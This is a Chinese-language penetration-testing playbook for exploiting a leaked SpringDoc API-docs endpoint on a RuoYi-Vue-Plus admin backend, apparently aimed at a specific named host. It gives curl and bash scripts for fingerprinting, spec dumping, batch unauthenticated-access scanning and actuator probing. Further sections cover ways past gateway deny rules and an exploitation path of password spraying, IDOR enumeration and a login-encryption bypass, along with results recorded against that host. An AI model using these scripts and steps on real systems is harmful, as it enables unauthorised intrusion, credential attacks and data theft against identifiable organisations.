## 一、前置条件

- 目标为 RuoYi-Vue-Plus / 若依系 Spring Boot 后台（单体或 gateway 后），SpringDoc 默认开启（依赖 springdoc-openapi-starter-webmvc-ui 或 webflux-ui）。
- 网关/nginx 未对 `^/v3/api-docs`、`^/swagger-ui` 做 403 或 allow/deny；或目标为测试环境（bate/test/uat）遗留配置。
- 无需任何账号、Cookie、Token。目标 443 可达即可。
- 本机出口有 HTTP 代理时必须显式 `--noproxy '*'`，否则代理会吃掉直连并返回代理页，造成假阴性。

## 二、步骤 1：指纹定性（10 秒）

```bash
T=https://bate.jiaotuai.cn
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0 Safari/537.36'
curl -sk --noproxy '*' -A "$UA" -D h.txt -o idx.html "$T/"
grep -iE '^(server|x-powered-by|x-application-context):' h.txt
curl -sk --noproxy '*' -A "$UA" -o docs.json -w 'CODE=%{http_code} SIZE=%{size_download} CT=%{content_type}\n' "$T/v3/api-docs"
head -c 200 docs.json
```

RuoYi-Vue-Plus 的判据：`docs.json` 以 `{"openapi":"3.0.1","info":{"title":"标题：RuoYi-Vue-Plus后台管理系统_接口文档"` 开头；`servers[0].url` 为 `http://<同域名>`；`components.securitySchemes` 为
`{"apiKey":{"type":"apiKey","name":"Authorization","in":"header"}}`（若依系用 Bearer JWT 塞在 Authorization 头）。

本次实测回显：
```
CODE=200 SIZE=523063 CT=application/json
{"openapi":"3.0.1","info":{"title":"标题：RuoYi-Vue-Plus后台管理系统_接口文档",...
```

## 三、步骤 2：统计与落盘（评估泄露范围）

```bash
python3 - <<'EOF'
import json, collections
d = json.load(open('docs.json'))
paths = d.get('paths', {})
ops = [(p, m.upper()) for p, v in paths.items() for m in v]
print('paths=', len(paths), 'operations=', len(ops), 'schemas=', len(d.get('components', {}).get('schemas', {})))
print(collections.Counter(m for _, m in ops))
# 生成可复用的探测清单：方法 路径 tag 是否需要鉴权 summary
rows = []
for p, v in paths.items():
    for m, op in v.items():
        rows.append(f"{m.upper():7} {p:70} {(op.get('tags') or ['-'])[0]:16} sec={bool(op.get('security'))}  {op.get('summary','')[:40]}")
open('apidocs_paths.txt','w').write('\n'.join(sorted(rows)))
EOF
wc -l apidocs_paths.txt
```

本次实测：`paths=448 operations=510 schemas=460`，方法分布 `GET 205 / POST 176 / PUT 63 / DELETE 56 / PATCH 4 / OPTIONS 3 / HEAD 3`，业务操作 504。
按 tag 归类可见的暴露面（若依标准 + AI 业务扩展）：
`/system/user` `/system/role` `/system/menu` `/system/dept` `/system/post` `/system/config` `/system/oss/config` `/system/notice` `/system/dict` `/monitor/online` `/monitor/cache` `/monitor/operlog` `/monitor/logininfor` `/tool/gen` `/code/gen` `/ai/user` `/ai/orders` `/ai/invoiceRequest` `/ai/activationCode` `/ai/agentManage/model` `/api/v1/user/login` `/smsLogin` `/wechat/api`。

高价值点：`/tool/gen`（代码生成器，拿到表结构后可推 SQL/字段）、`/system/oss/config`（OSS 配置读写，含 AK/SK 字段结构）、`/monitor/online`（在线用户/会话）、`/system/user/resetPwd`、`/ai/activationCode`（卡密体系）、`/ai/agentManage/model`。

## 四、步骤 3：逐条鉴权验证（关键，别把 HTTP 200 当漏洞）

若依系全局异常/鉴权统一包一层响应体：**未授权也是 HTTP 200**，body 里才有 `code`。判据：

| 现象 | 含义 |
|---|---|
| HTTP 200 + `{"code":401,"msg":"认证失败，无法访问系统资源","data":null}` | 已鉴权保护，正常 |
| HTTP 200 + `{"code":500,"msg":"Request method 'GET' not supported"}` | 路径存在、方法写错，认证层已过 → 该 handler 无鉴权拦截，换正确方法再测 |
| HTTP 200 + `{"code":200,"msg":"操作成功","data":{...}}` 或 `rows/total` 非空 | **真实未授权数据读取**，升格为 unauthorized |
| HTTP 200 + 大体积 HTML/SPA 外壳 | 前端 fallback 吞掉，不是接口 |

批量验证脚本（只读、幂等，只打 GET）：

```bash
T=https://bate.jiaotuai.cn; UA='Mozilla/5.0 Chrome/124.0'
grep -E '^GET ' apidocs_paths.txt | awk '{print $2}' | sort -u | while read -r p; do
  body=$(curl -sk --noproxy '*' -A "$UA" -m 10 -w '\n%{http_code}' "$T$p")
  code=$(echo "$body" | tail -1); b=$(echo "$body" | sed '$d' | head -c 120)
  case "$b" in
    *'"code":401'*) s=AUTHED ;; *'"code":500'*'method'*) s=METHOD_GAP ;; *'"code":200'*) s=UNAUTH_HIT ;; *) s=OTHER ;; esac
  printf '%-12s %-6s %-55s %s\n' "$s" "$code" "$p" "$b"
  sleep 0.3
done | tee unauth_scan.txt
grep UNAUTH_HIT unauth_scan.txt
```

本次实测（反向核验，证明本条只是文档泄露而非零凭据数据读取）：
```
/system/user/list       -> {"code":401,"msg":"认证失败，无法访问系统资源","data":null}
/system/config/list     -> {"code":401,"msg":"认证失败，无法访问系统资源","data":null}
/monitor/online/list    -> {"code":401,"msg":"认证失败，无法访问系统资源","data":null}
/tool/gen (GET)         -> {"code":500,"msg":"Request method 'GET' not supported","data":null}   ← 方法错，换 POST 继续测
```
`METHOD_GAP` 那一类是后续重点：说明拦截发生在 controller 内/方法级而非路径级，换 POST 且带 JSON 体常能直接进业务。

## 五、步骤 4：actuator 面探测

```bash
for a in health info metrics env beans heapdump configprops mappings threaddump prometheus loggers jolokia; do
  printf '/actuator/%-11s ' "$a"
  curl -sk --noproxy '*' -A "$UA" -o /dev/null -w 'CODE=%{http_code} SIZE=%{size_download}\n' "$T/actuator/$a"
done
curl -sk --noproxy '*' "$T/actuator/health"
```
本次实测：`/actuator/health` → `200 {"status":"UP"}`；`/actuator`、`/info`、`/metrics`、`/env`、`/beans`、`/heapdump` 全部 401。
结论：SecurityConfig 对 health 做了显式 `permitAll`（k8s 探针常见写法），不是 actuator 全开。只有 health 时不要写"actuator 未授权"，写"health 白名单放行，可做存活/时序判断"。

## 六、步骤 5：确认是配置遗漏而非设计（对照组）

```bash
for h in api.<domain> www.<domain> <prod-host>; do
  printf '%-28s ' "$h"
  curl -sk --noproxy '*' -o /dev/null -w 'CODE=%{http_code} SIZE=%{size_download}\n' "https://$h/v3/api-docs"
done
```
本次实测：`https://api.<生产域>/v3/api-docs` → `403 SIZE=548` 且 body 为 `<html><head><title>403 Forbidden</title>...<center>nginx</center>`。
判据：生产域同路径 403 + 548B nginx 拦截页 = 网关有 deny 规则；测试域 200 = 遗漏。这条对照能让报告从"接口文档开了"升级为"环境配置不一致导致的非预期暴露"。

## 七、失败/假阴性常见原因

1. **403 + 548B 左右 nginx 页**：网关已 deny（`location ~ ^/(v3/api-docs|swagger-ui)` 返回 403）。换其他 vhost、直连源站 IP 加 `-H 'Host:'`、试 `:8080/:9090` 容器直暴端口。
2. **404 + `{"timestamp":...,"status":404,"error":"Not Found","path":"/v3/api-docs"}`**：SpringDoc 未装或被 `springdoc.api-docs.enabled=false` 关掉；改试 `/v2/api-docs`（springfox）、`/doc.html`（knife4j）、`/v3/api-docs/swagger-config`（本次返回 `{"code":500,"msg":"No OpenAPI resource found for group: swagger-config"}`，说明 group 机制存在但组名不对，试 `/v3/api-docs/default`、`/v3/api-docs/v3`、`/v3/api-docs/admin`）。
3. **200 但只有 200~300 字节**：被 SPA fallback 吞了，检查 `content-type` 是否 `text/html`。
4. **本机代理**：不加 `--noproxy '*'` 常表现为 502/连接被重置/返回代理页。
5. **UA 拦截**：WAF 对默认 curl UA 返回 403，统一带浏览器 UA。
6. **接口全 401 就收工**：错。把文档里的全部字段名/必填项当字典，去测方法级缺口（POST 换 GET、GET 换 POST、加 `?ids=`/`?userId=`/`?deptId=` 越权参数），若依大量接口是 `@SaCheckPermission` 方法级注解，路径级不拦。

## 八、拿文档之后的加固利用路径（按顺序）

1. 用文档的 `servers[0].url` 确认真实后端地址（有时直接暴露内网 IP:port，可绕过网关）。
2. `/tool/gen` + `/code/gen`：代码生成器常带 `genTable`/`genTableColumn` 接口，若有方法级缺口可直接读全库表结构。
3. `/system/oss/config`：OSS 配置实体字段名 → 反推前端表单加密方式 → 结合若依登录加密绕过（KB: ruoyi-vueplus-frontend-encrypt-guard-bypass）打 `/auth/login`。
4. `/api/v1/user/login`、`/smsLogin`、`/wechat/api`：AI 业务侧登录口，文档里带完整参数结构，直接做口令喷洒（限速 ≤1 req/s，30 组内）。
5. `/ai/activationCode`、`/ai/orders`、`/ai/invoiceRequest`：业务数据接口，重点测 `ids`/`orderId` 遍历型 IDOR。

## 九、原始证据

```
$ curl -sk -A "$UA" https://bate.jiaotuai.cn/v3/api-docs -o bate_v3_api_docs.json
$ wc -c bate_v3_api_docs.json
523063 bate_v3_api_docs.json
$ head -c 120 bate_v3_api_docs.json
{"openapi":"3.0.1","info":{"title":"标题：RuoYi-Vue-Plus后台管理系统_接口文档","description":"描述：...
$ curl -sk https://bate.jiaotuai.cn/actuator/health
{"status":"UP"}
$ curl -sk -o /dev/null -w '%{http_code} %{size_download}\n' https://api.jiaotuai.cn/v3/api-docs
403 548
```

落盘文件：`bate_v3_api_docs.json`（523063B）、`apidocs_paths.txt`（580 行方法与路径清单）。